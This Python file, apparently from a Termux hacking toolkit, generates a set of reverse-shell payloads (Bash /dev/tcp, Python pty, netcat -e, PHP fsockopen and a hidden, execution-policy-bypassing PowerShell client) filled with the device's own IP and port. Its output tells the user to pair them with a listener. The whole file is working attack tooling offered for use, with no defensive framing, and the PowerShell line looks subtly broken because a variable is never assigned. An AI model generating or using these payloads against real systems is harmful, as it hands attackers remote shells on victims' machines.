import socket
from colorama import Fore, Style

def get_local_ip():
    """Dynamically find the IP of the Termux device."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        # Doesn't even have to be reachable
        s.connect(('10.255.255.255', 1))
        IP = s.getsockname()[0]
    except Exception:
        IP = '127.0.0.1'
    finally:
        s.close()
    return IP

def generate_payloads(port):
    ip = get_local_ip()
    result = [Fore.CYAN + f"\n[*] Generating Weaponized Payloads for LHOST: {ip} | LPORT: {port}"]
    result.append(Fore.YELLOW + "----------------------------------------------------------------")

    # The payload library
    payloads = {
        "Bash Reverse Shell": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
        "Python3 Reverse Shell": f"python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/bash\")'",
        "Netcat (Traditional)": f"nc {ip} {port} -e /bin/bash",
        "PHP One-Liner": f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        "PowerShell (Windows)": f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{ip}\",{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
    }

    for name, code in payloads.items():
        result.append(Fore.GREEN + f"\n[+] {name}:")
        result.append(Fore.WHITE + code)

    result.append("\n" + Fore.CYAN + "[*] Copy these and use them with the 'listen' command.")
    return result

